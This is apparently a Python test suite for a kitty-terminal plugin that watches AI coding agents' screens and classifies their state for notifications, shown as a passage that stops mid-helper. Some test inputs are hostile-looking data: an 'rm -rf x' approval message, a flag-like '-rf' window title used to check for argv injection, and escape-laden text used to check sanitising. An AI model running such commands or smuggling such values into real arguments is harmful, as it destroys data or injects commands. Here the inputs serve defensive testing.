import kmx_tmp  # noqa: F401  (temp dirs made here are removed at exit)
import json
import os
import stat
import sys
import tempfile
import time
import types
import unittest
from unittest import mock

sys.path.insert(0, os.path.join(os.path.dirname(__file__), "..", "python"))

from kittymux_notices import HANDED
import kittymux_scan as KS  # noqa: E402

DEVIN_THINKING = "  Thinking · 37m 8s (esc twice to interrupt)\n❯ Press Enter to send queued messages now\n"
PERMISSION = "Do you want to proceed?\n❯ 1. Yes\n  2. No\n"
IDLE = "╭────╮\n│ >  │\n╰────╯\n? for shortcuts\n"
WORKING = "✻ Cogitating… (12s · ↑ 340 tokens · esc to interrupt)\n"


class FakeBoss:
    def __init__(self):
        self.all_windows = []
        self.window_id_map = {}


class FakeKitty:
    """Stands in for kitty.fast_data_types: records timers instead of arming them."""
    def __init__(self):
        self.boss = FakeBoss()
        self.timers = {}
        self.next_id = 1
        self.removed = []

    def install(self):
        mod = types.ModuleType("kitty.fast_data_types")
        mod.get_boss = lambda: self.boss
        mod.add_timer = self.add_timer
        mod.remove_timer = self.remove_timer
        pkg = types.ModuleType("kitty")
        pkg.fast_data_types = mod
        self._saved = {k: sys.modules.get(k) for k in ("kitty", "kitty.fast_data_types")}
        sys.modules["kitty"], sys.modules["kitty.fast_data_types"] = pkg, mod

    def uninstall(self):
        for k, v in self._saved.items():
            if v is None:
                sys.modules.pop(k, None)
            else:
                sys.modules[k] = v

    def add_timer(self, fn, interval, repeat=True):
        tid = self.next_id
        self.next_id += 1
        self.timers[tid] = (fn, interval)
        return tid

    def remove_timer(self, tid):
        self.removed.append(tid)
        self.timers.pop(tid, None)


class FakeWindow:
    """`screen` is what the test sets (the visible text); like a real window, `window.screen` also has `.bell()`."""
    def __init__(self, wid, agent, screen, focused=False, title="agent"):
        self.id, self.agent, self.is_focused, self.title = wid, agent, focused, title
        self.child = types.SimpleNamespace(child_fd=None)
        self.text = screen
        self.bells = 0

    @property
    def screen(self):
        live = getattr(self, "screen_live", None)
        ns = types.SimpleNamespace(bell=self._bell, columns=getattr(self, "columns", 80))
        if live is not None:                       # a real kitty Screen: the live lines, whatever the scroll position
            ns.as_text_non_visual = lambda cb, as_ansi=False, wrap=False: [cb(l + "\n") for l in live.splitlines()]
        return ns

    @screen.setter
    def screen(self, text):
        self.text = text

    def _bell(self):
        self.bells += 1

    def as_text(self):
        return self.text

    def tabref(self):
        return None


class ScanBase(unittest.TestCase):
    def setUp(self):
        self.state = tempfile.mkdtemp()
        self._env = mock.patch.dict(os.environ, {"KITTYMUX_STATE": self.state, "KITTYMUX_NOTIFY": "0", "KITTYMUX_REX": "0"})    # not this computer's own Rex
        self._env.start()
        self.k = FakeKitty()
        self.k.install()
        for attr, val in (("scan_timer", None), ("interval", 0.0), ("last_sig", ""),
                          ("last_write", 0.0), ("panes", (0.0, {}))):
            setattr(KS._RT, attr, val)
        for d in (KS._RT.book, KS._RT.verdicts, KS._RT.notified, vars(KS._RT).setdefault("alerted", {})):
            d.clear()
        for key in ("decisions", "attention", "journal", "unread", "children", "notices", "notify_log", "autosave", "changes", "mutes"):
            vars(KS._RT).pop(key, None)
        vars(KS._RT).pop("agents_had_rows", None)
        vars(KS._RT).pop("agents_idle_sig", None)
        self._hypr = mock.patch("kittymux_layout.hypr_focus_on_activate", return_value=None)   # never depend on the compositor running the tests
        self._hypr.start()
        self.agent = mock.patch.object(KS, "agent_of", side_effect=lambda w: w.agent)
        self.agent.start()

    def tearDown(self):
        self._hypr.stop()
        self.agent.stop()
        self.k.uninstall()
        self._env.stop()

    def add(self, *wins):
        for w in wins:
            self.k.boss.all_windows.append(w)
            self.k.boss.window_id_map[w.id] = w


class VerdictTests(ScanBase):
    def test_a_working_verdict_says_what_it_is_doing_and_keeps_its_clock(self):
        # plan 016 §2: the row's second line comes from here; a new activity is not a new state, so "Working · 6m" keeps counting
        w = FakeWindow(1, "claude", "⏺ Bash(npm test)\n  ⎿  Running…\n\n✻ Pondering… (2s · esc to interrupt)\n\n> \n")
        self.add(w)
        with mock.patch.object(KS.time, "monotonic", return_value=1000.0):
            KS.scan_all()
        v = KS._RT.verdicts["1"]
        self.assertEqual((v["state"], v.get("activity")), ("working", "Bash: npm test"))
        w.text = "⏺ Read(src/cache.ts)\n  ⎿  Read 40 lines\n\n✻ Pondering… (9s · esc to interrupt)\n\n> \n"
        with mock.patch.object(KS.time, "monotonic", return_value=1010.0):
            KS.scan_all()
        v = KS._RT.verdicts["1"]
        self.assertEqual(v.get("activity"), "Read: src/cache.ts")
        self.assertEqual(v["ts_state"], 1000.0)

    def test_a_repaint_gap_keeps_the_activity_and_a_bare_working_line_drops_it(self):
        w = FakeWindow(3, "claude", "● Bash(npm test)\n  ⎿  Running…\n\n✻ Pondering… (2s · esc to interrupt)\n")
        self.add(w)
        KS.scan_all()
        self.assertEqual(KS._RT.verdicts["3"].get("activity"), "Bash: npm test")
        w.text = "● Bash(npm test)\n  ⎿  Running…\n"                   # one frame without the busy line: still working (grace)
        KS.scan_all()
        if KS._RT.verdicts["3"]["state"] == "working":
            self.assertEqual(KS._RT.verdicts["3"].get("activity"), "Bash: npm test")
        w.text = "• Working (4s • esc to interrupt)\n"                  # the screen says nothing more: no stale activity
        KS.scan_all()
        self.assertNotIn("activity", KS._RT.verdicts["3"])

    def test_private_mode_keeps_the_activity_off_the_row_and_out_of_the_snapshot(self):
        # CodeRabbit on #57: the activity is screen text; in private mode it is neither shown nor written to scan-<pid>.json
        w = FakeWindow(4, "claude", "● Read(src/private-plans.md)\n  ⎿  Read 4 lines\n\n✻ Pondering… (2s · esc to interrupt)\n")
        self.add(w)
        with mock.patch.dict(os.environ, {"KITTYMUX_NOTIFY_PRIVATE": "1"}):
            KS.scan_all()
            self.assertEqual(KS._RT.verdicts["4"]["state"], "working")
            self.assertNotIn("activity", KS._RT.verdicts["4"])
            w.text = "● Read(src/private-plans.md)\n  ⎿  Read 4 lines\n"          # a repaint gap keeps nothing either
            KS.scan_all()
            self.assertNotIn("activity", KS._RT.verdicts["4"])
        KS._flush(0.0, force=True)
        with open(KS.scan_path(), encoding="utf-8") as f:
            self.assertNotIn("private-plans", f.read())

    def test_private_mode_switched_on_mid_work_drops_the_activity_at_once(self):
        # CodeRabbit on #57: dropping the activity is a change; the snapshot is rewritten and the row redrawn on that tick,
        # not at the next heartbeat, and the state's clock keeps running
        w = FakeWindow(5, "claude", "● Read(src/private-plans.md)\n  ⎿  Read 4 lines\n\n✻ Pondering… (2s · esc to interrupt)\n")
        self.add(w)
        with mock.patch.object(KS.time, "monotonic", return_value=1000.0):
            KS.scan_all()
        self.assertEqual(KS._RT.verdicts["5"].get("activity"), "Read: src/private-plans.md")
        with open(KS.scan_path(), encoding="utf-8") as f:
            self.assertIn("private-plans", f.read())
        with mock.patch.dict(os.environ, {"KITTYMUX_NOTIFY_PRIVATE": "1"}), \
                mock.patch.object(KS.time, "monotonic", return_value=1001.0):
            self.assertTrue(KS.scan_window(w, 1001.0))          # the row is redrawn
            KS._RT.verdicts["5"]["activity"] = "Read: src/private-plans.md"     # as before this tick
            KS.scan_all()
        v = KS._RT.verdicts["5"]
        self.assertNotIn("activity", v)
        self.assertEqual((v["state"], v["ts_state"]), ("working", 1000.0))
        with open(KS.scan_path(), encoding="utf-8") as f:
            self.assertNotIn("private-plans", f.read())

    def test_the_row_redrawn_on_a_dropped_activity_reads_the_new_snapshot(self):
        # CodeRabbit on #57: the bar reads verdicts from scan-<pid>.json (kittymux_agents.merge_scan), so scan_all and poke
        # write it BEFORE they redraw; with motion off nothing else redraws the row, so it must be right on that redraw
        import kittymux_agents
        drawn = []

        class TM:
            os_window_id = 1

            def update_tab_bar_data(self):            # what the bar's draw would read now
                try:
                    with open(KS.scan_path(), encoding="utf-8") as f:
                        snapshot = json.load(f)
                except OSError:
                    snapshot = {}                      # not written yet
                entry = kittymux_agents.merge_scan({}, snapshot).get("6") or {}
                drawn.append(entry.get("activity"))

            def mark_tab_bar_dirty(self):
                pass

        tm = TM()
        tab = types.SimpleNamespace(tab_manager_ref=lambda: tm)
        busy = "● Read(src/private-plans.md)\n  ⎿  Read 4 lines\n\n✻ Pondering… (2s · esc to interrupt)\n"
        w = FakeWindow(6, "claude", busy)
        w.tabref = lambda: tab
        self.add(w)
        with mock.patch.object(KS.time, "monotonic", return_value=1000.0):
            KS.scan_all()
        self.assertEqual(drawn[-1], "Read: src/private-plans.md")
        with mock.patch.dict(os.environ, {"KITTYMUX_NOTIFY_PRIVATE": "1"}), \
                mock.patch.object(KS.time, "monotonic", return_value=1001.0):
            KS.scan_all()                          # no forced flush: the tick's own write
        self.assertIsNone(drawn[-1])
        n = len(drawn)
        with mock.patch.object(KS.time, "monotonic", return_value=1002.0):
            KS.scan_all()
        self.assertEqual(drawn[-1], "Read: src/private-plans.md")
        with mock.patch.dict(os.environ, {"KITTYMUX_NOTIFY_PRIVATE": "1"}), \
                mock.patch.object(KS.time, "monotonic", return_value=1003.0):
            n = len(drawn)
            KS.poke(w)                             # a hook fired: the same order
        self.assertGreater(len(drawn), n)
        self.assertIsNone(drawn[-1])

    def test_the_pixel_row_follows_private_mode_through_the_real_bar_path(self):
        # CodeRabbit on #57: the real path, motion off: scan_all writes the snapshot, its redraw builds the pixel row with
        # tab_bar._px_row, which reads the verdict through _panes_state -> kittymux_agents.merge_scan
        from pathlib import Path
        sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
        from test_tab_bar_header import load_tab_bar
        with mock.patch("importlib.reload", side_effect=lambda m: m):     # loading tab_bar reloads every kittymux module: keep this test's patches
            tb, tb_boss = load_tab_bar()
        busy = "● Read(src/private-plans.md)\n  ⎿  Read 4 lines\n\n✻ Pondering… (2s · esc to interrupt)\n"
        w = FakeWindow(7, "claude", busy)
        bar_tab = types.SimpleNamespace(tab_id=1, is_active=True, needs_attention=False, has_activity_since_last_focus=False)
        kitty_tab = types.SimpleNamespace(active_window=w, windows=[w])
        tb_boss.tab_for_id = lambda tid: kitty_tab if tid == 1 else None
        rows = []

        class TM:
            os_window_id = 1

            def update_tab_bar_data(self):            # kitty's TabManager: the bar's draw runs here
                tb._new_pass()
                rows.append(tb._px_row(bar_tab, None))

            def mark_tab_bar_dirty(self):
                pass

        tm = TM()
        w.tabref = lambda: types.SimpleNamespace(tab_manager_ref=lambda: tm)
        self.add(w)
        with mock.patch.object(tb, "_SCAN_JSON", Path(KS.scan_path())), \
                mock.patch.object(tb, "_PANES_JSON", Path(self.state) / "panes-none.json"), \
                mock.patch.object(tb, "_active_window_info", return_value=("", [["claude"]], "")), \
                mock.patch.object(tb, "_shown_title", return_value="plans"), \
                mock.patch.object(tb, "_close_ask", return_value=""), mock.patch.object(tb, "_px_stack", return_value=()):
            with mock.patch.object(KS.time, "monotonic", return_value=1000.0):
                KS.scan_all()
            self.assertEqual((rows[-1].state, rows[-1].meta.split(" · ")[0]), ("working", "Read: src/private-plans.md"))
            with mock.patch.dict(os.environ, {"KITTYMUX_NOTIFY_PRIVATE": "1"}), \
                    mock.patch.object(KS.time, "monotonic", return_value=1001.0):
                KS.scan_all()                          # private mode on, mid-work: the redraw on this tick
            self.assertEqual((rows[-1].state, rows[-1].meta), ("working", ""))
            self.assertNotIn("private-plans", rows[-1].meta)

    def test_a_working_report_over_a_quiet_screen_keeps_the_last_activity(self):
        # CodeRabbit on #57: an OSC 7501 `working` report makes the marker "working" over a screen with no busy line; that
        # screen says nothing, so the last step stays (like a repaint gap) instead of dropping back to "Working"
        w = FakeWindow(8, "claude", "● Bash(npm test)\n  ⎿  Running…\n\n✻ Pondering… (2s · esc to interrupt)\n")
        w.user_vars = {}
        self.add(w)
        KS.scan_all()
        self.assertEqual(KS._RT.verdicts["8"].get("activity"), "Bash: npm test")
        w.user_vars = {"kittymux_psp": json.dumps({"state": "working", "t": time.time()})}
        w.text = "● Bash(npm test)\n  ⎿  Running…\n"
        KS.scan_all()
        self.assertEqual((KS._RT.verdicts["8"]["state"], KS._RT.verdicts["8"].get("activity")), ("working", "Bash: npm test"))
        with mock.patch.dict(os.environ, {"KITTYMUX_NOTIFY_PRIVATE": "1"}):
            KS.scan_all()                                   # the carry is gated on private mode like the repaint gap's
        self.assertNotIn("activity", KS._RT.verdicts["8"])
        w.text = "• Working (4s • esc to interrupt)\n"     # the screen itself says nothing more: dropped, report or not
        KS.scan_all()
        self.assertNotIn("activity", KS._RT.verdicts["8"])

    def test_a_waiting_verdict_has_no_activity(self):
        self.add(FakeWindow(2, "claude", PERMISSION))
        KS.scan_all()
        self.assertNotIn("activity", KS._RT.verdicts["2"])

    def test_devin_thinking_is_working_not_waiting(self):      # the screenshot bug
        w = FakeWindow(1, "devin", DEVIN_THINKING)
        self.add(w)
        KS.scan_all()
        self.assertEqual(KS._RT.verdicts["1"]["state"], "working")
        self.assertEqual(KS._RT.verdicts["1"]["reason"], "")

    def test_permission_prompt_is_waiting_with_reason(self):
        self.add(FakeWindow(2, "claude", PERMISSION))
        KS.scan_all()
        v = KS._RT.verdicts["2"]
        self.assertEqual(v["state"], "waiting")
        self.assertIn("Do you want to proceed", v["reason"])

    def test_limit_screen(self):
        self.add(FakeWindow(3, "claude", "Claude usage limit reached. Your limit will reset at 5pm.\n"))
        morning = 1_790_000_000 - (1_790_000_000 % 86400) + 10 * 3600          # 10:00 UTC: 5pm is still ahead (the verdict must not depend on the hour the suite runs)
        with mock.patch.object(KS, "_wall", return_value=morning), mock.patch.object(KS, "_tz", return_value=0.0):
            KS.scan_all()
        self.assertEqual(KS._RT.verdicts["3"]["state"], "limited")

    def test_idle_agent_has_a_verdict_but_it_is_idle(self):
        self.add(FakeWindow(4, "codex", IDLE))
        KS.scan_all()
        self.assertEqual(KS._RT.verdicts["4"]["state"], "idle")

    def test_plain_shell_gets_no_verdict(self):
        self.add(FakeWindow(5, None, PERMISSION))                # same text, but no agent here
        KS.scan_all()
        self.assertNotIn("5", KS._RT.verdicts)

    def test_agent_that_exits_is_cleared(self):
        w = FakeWindow(6, "claude", DEVIN_THINKING)
        self.add(w)
        KS.scan_all()
        w.agent = None
        KS.scan_all()
        self.assertEqual(KS._RT.verdicts["6"]["state"], "")

    def test_closed_windows_are_forgotten(self):
        w = FakeWindow(7, "claude", DEVIN_THINKING)
        self.add(w)
        KS.scan_all()
        self.k.boss.all_windows.clear()
        KS.scan_all()
        self.assertNotIn("7", KS._RT.verdicts)
        self.assertNotIn("7", KS._RT.book)

    def test_hook_state_is_an_input(self):
        os.makedirs(self.state, exist_ok=True)
        with open(KS._panes_path(), "w") as f:
            json.dump({"8": {"status": "waiting", "msg": "Approve: rm -rf x?", "ts_status": time.monotonic()}}, f)
        self.add(FakeWindow(8, "claude", IDLE))
        KS.scan_all()
        self.assertEqual(KS._RT.verdicts["8"]["state"], "waiting")

    def test_idle_notification_hook_does_not_cause_waiting(self):
        with open(KS._panes_path(), "w") as f:
            json.dump({"9": {"status": "waiting", "msg": "Claude is waiting for your input", "ts_status": 1.0}}, f)
        self.add(FakeWindow(9, "claude", IDLE, focused=True))
        KS.scan_all()
        self.assertEqual(KS._RT.verdicts["9"]["state"], "idle")

    def test_unfocused_finished_agent_with_idle_notification_is_done_not_waiting(self):
        with open(KS._panes_path(), "w") as f:
            json.dump({"10": {"status": "waiting", "msg": "", "ts_status": time.monotonic()}}, f)
        self.add(FakeWindow(10, "claude", IDLE))
        with mock.patch.object(KS, "_notify") as notify:
            KS.scan_all()
        self.assertEqual(KS._RT.verdicts["10"]["state"], "done")
        notify.assert_not_called()                              # nothing here asks for you


class NotifyTests(ScanBase):
    def test_notifies_once_when_an_unfocused_agent_starts_needing_you(self):
        w = FakeWindow(1, "claude", PERMISSION)
        self.add(w)
        w.screen = IDLE
        KS.scan_all()  # establish a baseline before a new request appears
        w.screen = PERMISSION
        with mock.patch.object(KS, "_notify") as notify:
            KS.scan_all()
            KS.scan_all()
            KS.scan_all()
        self.assertEqual(notify.call_count, 1)
        self.assertEqual(notify.call_args[0][1], "waiting")

    def test_first_seen_attention_does_not_replay_notifications_or_bells(self):
        for wid, text in ((1, PERMISSION), (2, "Claude usage limit reached")):
            w = FakeWindow(wid, "claude", text)
            self.add(w)
        with mock.patch.object(KS, "_notify") as notify:
            KS.scan_all()
        notify.assert_not_called()
        self.assertEqual([w.bells for w in self.k.boss.all_windows], [0, 0])
        self.assertEqual(KS._RT.verdicts["1"]["state"], "waiting")
        self.assertEqual(KS._RT.verdicts["2"]["state"], "limited")

    def test_approved_hook_stays_cleared_across_scanner_ticks(self):
        w = FakeWindow(1, "claude", PERMISSION)
        self.add(w)
        entry = {"status": "waiting", "ts_status": 90.0, "msg": "Approve this command?"}
        with mock.patch.object(KS, "_panes", return_value={"1": entry}):
            KS.scan_window(w, 100.0)
            w.screen = DEVIN_THINKING
            KS.scan_window(w, 101.0)
            w.screen = IDLE
            KS.scan_window(w, 105.0)
            self.assertEqual(KS._RT.verdicts["1"]["state"], "done")
            w.is_focused = True
            KS.scan_window(w, 106.0)
            w.is_focused = False
            KS.scan_window(w, 107.0)
            self.assertEqual(KS._RT.verdicts["1"]["state"], "idle")

    def test_a_prompt_that_is_over_leaves_the_inbox(self):
        """2026-11-12: an Antigravity permission event stayed unread for hours after the prompt was gone."""
        import kittymux_inbox as I
        for wid in (1, 2):
            w = FakeWindow(wid, "claude", PERMISSION)
            self.add(w)
            KS.scan_window(w, 100.0)
            I.add(self.state, I.make_event("permission", "claude", wid, "screen", 100.0, pid=os.getpid()))
            I.add(self.state, I.make_event("done", "claude", wid, "agent", 99.0, pid=os.getpid()))
        unread = lambda: sorted((e["w"], e["kind"]) for e in I.load(self.state) if e["status"] == "unread")
        w1, w2 = self.k.boss.all_windows
        w1.screen = DEVIN_THINKING                         # answered: it works again
        KS.scan_window(w1, 101.0)
        self.assertEqual(unread(), [("1", "done"), ("2", "done"), ("2", "permission")])
        self.agent.stop()                                  # detection fails (it raised): that is not "the agent exited"
        with mock.patch.object(KS, "agent_of", side_effect=OSError("tty gone")):
            KS.scan_window(w2, 101.5)
        self.agent.start()
        self.assertIn(("2", "permission"), unread())
        w2.agent = None                                    # the agent exited
        KS.scan_window(w2, 102.0)
        self.assertEqual(unread(), [("1", "done"), ("2", "done")])

    def test_a_scrolled_pane_is_judged_by_its_live_screen(self):
        """2026-11-13, measured in a real kitty: scrolled up 100 lines, window.as_text() returns the old output the user is
        reading, so a waiting agent's prompt vanished (and old prompt text in history could read as live)."""
        w = FakeWindow(1, "claude", "old output line 202\nold output line 203\n")     # what as_text() shows, scrolled
        live = PERMISSION
        w.screen_live = live
        self.add(w)
        KS.scan_window(w, 100.0)
        self.assertEqual(KS._RT.verdicts["1"]["state"], "waiting")
        self.assertEqual(KS._screen_text(w), live)

    def test_working_does_not_notify(self):
        self.add(FakeWindow(1, "claude", DEVIN_THINKING))
        with mock.patch.object(KS, "_notify") as notify:
            KS.scan_all()
        notify.assert_not_called()

    def test_text_is_escaped_and_bounded(self):
        out = KS._plain("<b>bold</b> & <a href='x'>link</a>", 200)
        self.assertNotIn("<", out)
        self.assertNotIn(">", out)
        self.assertIn("&amp;", out)
        self.assertLessEqual(len(KS._plain("z" * 500, 60)), 60)

    def test_respects_the_off_switch(self):
        with mock.patch.dict(os.environ, {"KITTYMUX_NOTIFY": "0"}), \
             mock.patch("kittymux_scan.subprocess.Popen") as popen, mock.patch("kittymux_scan.shutil.which", return_value="x"):
            KS._notify(FakeWindow(1, "claude", ""), "waiting", "hi")
        popen.assert_not_called()


class DecisionLogTests(ScanBase):
    def events(self):
        return list(vars(KS._RT).get("decisions", []))

    def test_state_changes_are_recorded_with_their_reason(self):
        w = FakeWindow(1, "claude", DEVIN_THINKING)
        self.add(w)
        with mock.patch.object(KS, "_notify", return_value="sent"):
            KS.scan_window(w, 100.0)
            w.screen = PERMISSION
            KS.scan_window(w, 101.0)
        states = [(e["frm"], e["to"], e["why"]) for e in self.events() if e["kind"] == "state"]
        self.assertEqual([(a, b) for a, b, _ in states], [("", "working"), ("working", "waiting")])
        self.assertIn("busy marker", states[0][2])
        self.assertIn("prompt", states[1][2])
        self.assertEqual(KS._RT.verdicts["1"]["why"], states[1][2])                  # the published verdict carries it too

    def test_a_short_run_that_finishes_is_logged_as_held_back_with_its_duration(self):
        w = FakeWindow(1, "claude", DEVIN_THINKING)
        self.add(w)
        KS.scan_window(w, 100.0)
        w.screen = IDLE
        for t in (102.0, 104.0, 108.0):
            KS.scan_window(w, t)
        held = [e for e in self.events() if e["kind"] == "notify" and e["state"] == "done"]
        self.assertEqual(len(held), 1)
        self.assertEqual(held[0]["outcome"], "inbox only: finish judged from the screen alone and the run was short (< 60 s)")

    def test_notify_reports_why_it_did_not_send(self):
        w = FakeWindow(1, "claude", "")
        with mock.patch.dict(os.environ, {"KITTYMUX_NOTIFY": "1"}), mock.patch("kittymux_scan.shutil.which", return_value="x"), \
                mock.patch("kittymux_scan.subprocess.Popen") as popen:
            w.is_focused = True
            self.assertEqual(KS._notify(w, "waiting", "q"), "suppressed: you are looking at it")
            w.is_focused = False
            self.assertEqual(KS._notify(w, "waiting", "q"), HANDED)
            self.assertTrue(KS._notify(w, "waiting", "q").startswith("suppressed: this window was notified less than"))
            self.assertEqual(popen.call_count, 1)
        with mock.patch.dict(os.environ, {"KITTYMUX_NOTIFY": "0"}):
            self.assertEqual(KS._notify(FakeWindow(2, "claude", ""), "waiting", "q"), "suppressed: notifications are switched off")

    def test_the_log_is_bounded_in_memory_and_on_disk_and_private(self):
        for i in range(6000):
            KS._record("state", str(i % 20), "claude", frm="idle", to="working", why="the screen shows a busy marker " + "x" * 40)
        self.assertEqual(len(self.events()), KS.DECISION_KEEP)
        path = KS.decisions_path()
        self.assertLessEqual(os.path.getsize(path), KS.DECISION_FILE_MAX + 400)
        self.assertEqual(stat.S_IMODE(os.stat(path).st_mode), 0o600)
        with open(path) as f:
            lines = f.read().splitlines()
        self.assertLessEqual(len(lines), KS.DECISION_FILE_MAX // 100 + 1)
        json.loads(lines[-1])                                                          # still valid JSON lines after rotation

    def test_recording_never_raises(self):
        with mock.patch.object(KS, "_append_decision", side_effect=OSError("disk full")):
            KS._record("state", "1", "claude", frm="", to="idle", why="x")           # must not propagate into kitty
        KS._record("state", "1", "claude", frm="", to=object(), why="x")             # unserialisable: dropped quietly


class TimerTests(ScanBase):
    def test_ensure_started_is_idempotent(self):
        for _ in range(5):
            KS.ensure_started()
        self.assertEqual(len(self.k.timers), 1)

    def test_restart_replaces_instead_of_stacking(self):
        KS.ensure_started()
        for _ in range(4):
            KS.restart()
        self.assertEqual(len(self.k.timers), 1)

    def test_reloading_the_module_does_not_forget_the_timer(self):
        import importlib
        KS.ensure_started()
        importlib.reload(KS)                 # what tab_bar.py does on every config reload
        KS.ensure_started()
        self.assertEqual(len(self.k.timers), 1)

    def test_stop_removes_every_timer(self):
        self.add(FakeWindow(1, "claude", DEVIN_THINKING))
        KS.ensure_started()
        KS.scan_all()
        self.assertEqual(len(self.k.timers), 1)                  # the scanner, and no clock for a spinner
        KS.stop()
        self.assertEqual(self.k.timers, {})

    def test_scan_cadence_follows_agent_presence(self):
        KS.scan_all()
        self.assertEqual(KS._RT.interval, KS.SCAN_IDLE)
        self.add(FakeWindow(1, "claude", DEVIN_THINKING))
        KS.scan_all()
        self.assertEqual(KS._RT.interval, KS.SCAN_FAST)

    def test_no_kitty_means_no_timer_and_no_crash(self):
        self.k.boss = None
        self.assertFalse(KS.ensure_started())
        KS.scan_all()


class FileTests(ScanBase):
    def test_the_snapshot_stays_private_over_a_leftover_temp_file(self):
        # it holds the verdicts' screen-derived words (reason, activity): 0600 even when a wider .tmp was left behind
        path = KS.scan_path()
        os.makedirs(os.path.dirname(path), exist_ok=True)
        with open(path + ".tmp", "w") as f:
            f.write("{}")
        os.chmod(path + ".tmp", 0o644)
        self.add(FakeWindow(1, "claude", "● Bash(npm test)\n\n✻ Pondering… (2s · esc to interrupt)\n"))
        KS.scan_all()                                   # the first write reuses the leftover file
        self.assertEqual(stat.S_IMODE(os.stat(path).st_mode), 0o600)

    def test_verdict_file_is_private(self):
        self.add(FakeWindow(1, "claude", PERMISSION))
        KS.scan_all()
        self.assertEqual(stat.S_IMODE(os.stat(KS.scan_path()).st_mode), 0o600)
        with open(KS.scan_path()) as f:
            data = json.load(f)
        self.assertEqual(data["1"]["state"], "waiting")
        self.assertFalse([n for n in os.listdir(self.state) if n.endswith(".tmp")])

    def test_unchanged_verdicts_are_not_rewritten_within_the_heartbeat(self):
        self.add(FakeWindow(1, "claude", DEVIN_THINKING))
        KS.scan_all()
        with mock.patch("kittymux_scan.os.replace") as replace:
            for _ in range(5):
                KS.scan_all()
        replace.assert_not_called()

    def test_heartbeat_refreshes_an_unchanged_file(self):
        self.add(FakeWindow(1, "claude", DEVIN_THINKING))
        KS.scan_all()
        KS._RT.last_write -= KS.HEARTBEAT + 1
        with mock.patch("kittymux_scan.os.replace") as replace:
            KS.scan_all()
        replace.assert_called_once()

    def test_stored_reason_is_cleaned_and_bounded(self):
        evil = "Do you want to proceed? \x1b[31m" + "x" * 500 + "\x07"
        self.add(FakeWindow(1, "claude", evil))
        KS.scan_all()
        reason = KS._RT.verdicts["1"]["reason"]
        self.assertLessEqual(len(reason), 100)
        self.assertTrue(all(ord(c) >= 32 and ord(c) != 127 for c in reason))


class CompletionNotifyTests(ScanBase):
    def finish(self, worked, focused=False, first_sight=False):
        w = FakeWindow(1, "claude", DEVIN_THINKING if not first_sight else IDLE, focused=focused)
        self.add(w)
        t = 1000.0
        with mock.patch.object(KS.time, "monotonic", return_value=t):
            KS.scan_all()
        w.screen = IDLE
        with mock.patch.object(KS, "_notify") as notify:
            for dt in (worked, worked + KS.DONE_SETTLE + 0.2):          # it turns idle, and STAYS idle
                with mock.patch.object(KS.time, "monotonic", return_value=t + dt):
                    KS.scan_all()
        return notify, KS._RT.verdicts["1"]["state"]

    def test_a_long_run_judged_from_the_screen_alone_notifies_after_a_minute(self):
        notify, state = self.finish(worked=90)
        self.assertEqual(state, "done")
        notify.assert_called_once()
        self.assertEqual(notify.call_args[0][1], "done")

    def test_a_screen_only_finish_under_a_minute_is_inbox_only_not_a_popup(self):
        # inferring "finished" from a quiet screen is the one thing that can be wrong: it never interrupts you for a short run
        notify, state = self.finish(worked=40)
        self.assertEqual(state, "done")                                  # still shown in the bar…
        notify.assert_not_called()                                       # …but no popup
        done = [e for e in KS._inbox().load(self.state) if e["kind"] == "done"]
        self.assertEqual(len(done), 1)                                   # …and it is in the inbox, marked low confidence
        self.assertEqual((done[0]["confidence"], done[0]["sources"]), ("low", ["screen"]))

    def test_a_quick_reply_does_not(self):
        notify, state = self.finish(worked=5)
        self.assertEqual(state, "done")
        notify.assert_not_called()

    def test_a_window_seen_for_the_first_time_never_notifies(self):
        self.add(FakeWindow(2, "claude", IDLE))
        with open(KS._panes_path(), "w") as f:
            json.dump({"2": {"status": "done", "ts_status": time.monotonic()}}, f)
        with mock.patch.object(KS, "_notify") as notify:
            KS.scan_all()
        self.assertEqual(KS._RT.verdicts["2"]["state"], "done")
        notify.assert_not_called()

    def test_finishing_in_front_of_you_does_not(self):
        notify, state = self.finish(worked=40, focused=True)
        self.assertEqual(state, "idle")
        notify.assert_not_called()

    def test_needing_you_rings_the_bell_once_but_finishing_does_not(self):
        w = FakeWindow(1, "claude", PERMISSION)
        self.add(w)
        w.screen = IDLE
        KS.scan_all()
        w.screen = PERMISSION
        with mock.patch.object(KS, "_notify"):
            KS.scan_all()
            KS.scan_all()
        self.assertEqual(w.bells, 1)
        done, _ = self.finish(worked=40)
        self.assertEqual(self.k.boss.window_id_map[1].bells, 0)

    def test_bell_is_silent_when_focused_or_switched_off(self):
        focused = FakeWindow(1, "claude", PERMISSION, focused=True)
        off = FakeWindow(2, "claude", PERMISSION)
        self.add(focused, off)
        with mock.patch.object(KS, "_notify"), mock.patch.dict(os.environ, {"KITTYMUX_BELL": "0"}):
            KS.scan_all()
        self.assertEqual((focused.bells, off.bells), (0, 0))

    def test_done_has_its_own_off_switch(self):
        w = FakeWindow(1, "claude", "")
        with mock.patch("kittymux_scan.subprocess.Popen") as popen, mock.patch("kittymux_scan.shutil.which", return_value="x"):
            with mock.patch.dict(os.environ, {"KITTYMUX_NOTIFY": "1", "KITTYMUX_NOTIFY_DONE": "0"}):
                KS._notify(w, "done", "")
                popen.assert_not_called()
                KS._notify(w, "waiting", "Approve?")
                popen.assert_called_once()

    def test_the_helper_gets_a_safe_argv(self):
        w = FakeWindow(7, "claude", "", title="-rf <b>x</b>")
        with mock.patch("kittymux_notices.show", return_value=("", None)) as show, mock.patch("kittymux_scan.shutil.which", return_value="x"), \
                mock.patch.dict(os.environ, {"KITTYMUX_NOTIFY": "1"}):
            KS._notify(w, "done", "")
        argv = show.call_args[0][1]
        self.assertTrue(argv[0].endswith("bin/mux-notify"))
        self.assertEqual(argv[2], "7")
        self.assertEqual(argv[4:6], ["low", "kittymux.done"])
        self.assertNotIn("<", argv[6])
        self.assertTrue(os.access(argv[0], os.X_OK))


class PromptTests(ScanBase):
    """A plain terminal waiting on you (sudo, ssh, pacman…) is announced like an agent that needs you; the verdict is untouched."""
    SUDO = "resolving dependencies...\n[sudo] password for someone-private: "

    def setUp(self):
        super().setUp()
        for attr in ("prompt", "prompt_seen", "unread", "prompt_on"):
            vars(KS._RT).pop(attr, None)
        self.job = ["sudo", "pacman", "-Syu"]
        self._fg = mock.patch.object(KS, "fg_job", side_effect=lambda w: (self.job, True) if self.job else ([], False))
        self._fg.start()

    def tearDown(self):
        self._fg.stop()
        super().tearDown()

    def events(self):
        return KS._inbox().load(self.state)

    def seen_then(self, w, text, *times):
        """Scan once on a quiet screen (so the window is no longer 'first sight'), then show `text` and scan at each time."""
        w.screen = "$ "
